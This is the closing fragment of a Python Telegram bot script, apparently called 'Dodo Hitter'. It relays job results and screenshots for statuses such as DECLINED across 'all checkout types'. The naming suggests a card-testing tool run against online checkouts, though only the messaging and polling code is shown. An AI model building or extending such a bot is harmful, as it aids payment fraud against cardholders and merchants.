                bot.edit_message_text(text_out, message.chat.id, status_msg.message_id)
            except Exception as e:
                log.warning(f"edit_message_text failed: {e}")
                try:
                    bot.send_message(message.chat.id, text_out)
                except Exception:
                    pass
            # Optional: send screenshot if present
            if res.get("screenshot_b64") and res.get("status") in ("ERROR", "DECLINED", "UNKNOWN"):
                try:
                    import io
                    img = base64.b64decode(res["screenshot_b64"])
                    bot.send_photo(message.chat.id, io.BytesIO(img), caption=f"{res.get('status')} | {res.get('mode')}")
                except Exception:
                    pass
        except Exception as e:
            log.exception("callback error")
            try:
                bot.edit_message_text(f"ERROR: {str(e)[:150]}", message.chat.id, status_msg.message_id)
            except Exception:
                pass

    fut = executor.submit(_run)
    fut.add_done_callback(_callback)

if __name__ == "__main__":
    log.info("Dodo Hitter bot starting (Fully Compatible — all checkout types)...")
    bot.infinity_polling(timeout=60, long_polling_timeout=30)
